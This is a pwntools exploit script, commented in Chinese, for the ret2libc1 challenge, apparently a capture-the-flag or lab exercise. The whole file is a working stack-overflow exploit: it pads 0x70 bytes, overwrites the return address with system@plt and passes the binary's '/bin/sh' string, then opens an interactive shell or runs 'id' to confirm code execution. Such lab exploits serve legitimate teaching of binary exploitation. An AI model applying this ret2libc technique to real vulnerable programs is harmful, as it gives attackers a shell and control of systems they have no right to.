#!/usr/bin/env python3
"""ret2libc1：二进制自带 system@plt 和 "/bin/sh" 字符串，直接构造 system 的栈帧完成调用。
调用约定（i386 cdecl）：system 返回地址在 [esp]，参数在 [esp+4]。"""
import os
from pwn import *

context.update(arch='i386', os='linux', log_level='info')

BIN = './ret2libc1'
RUNNER = os.environ.get('RUN32')
OFFSET = 0x70

elf = ELF(BIN, checksec=False)
system_plt = elf.plt['system']
binsh = elf.symbols['binsh']
print('system@plt=%#x binsh=%#x' % (system_plt, binsh))

payload = flat(
    b'A' * OFFSET,
    system_plt,       # main() 返回后进入 system@plt
    0xdeadbeef,       # system 的返回地址（占位，shell 退出后无意义）
    binsh,            # system 的参数
)

argv = ([RUNNER] if RUNNER else []) + [BIN]
p = process(argv)
p.recvuntil(b'>_<')
p.sendline(payload)
if os.environ.get('VERIFY'):
    p.sendline(b'echo PWNED_ret2libc1; id; exit')
    print(p.recvall(timeout=3).decode(errors='replace'))
else:
    p.interactive()
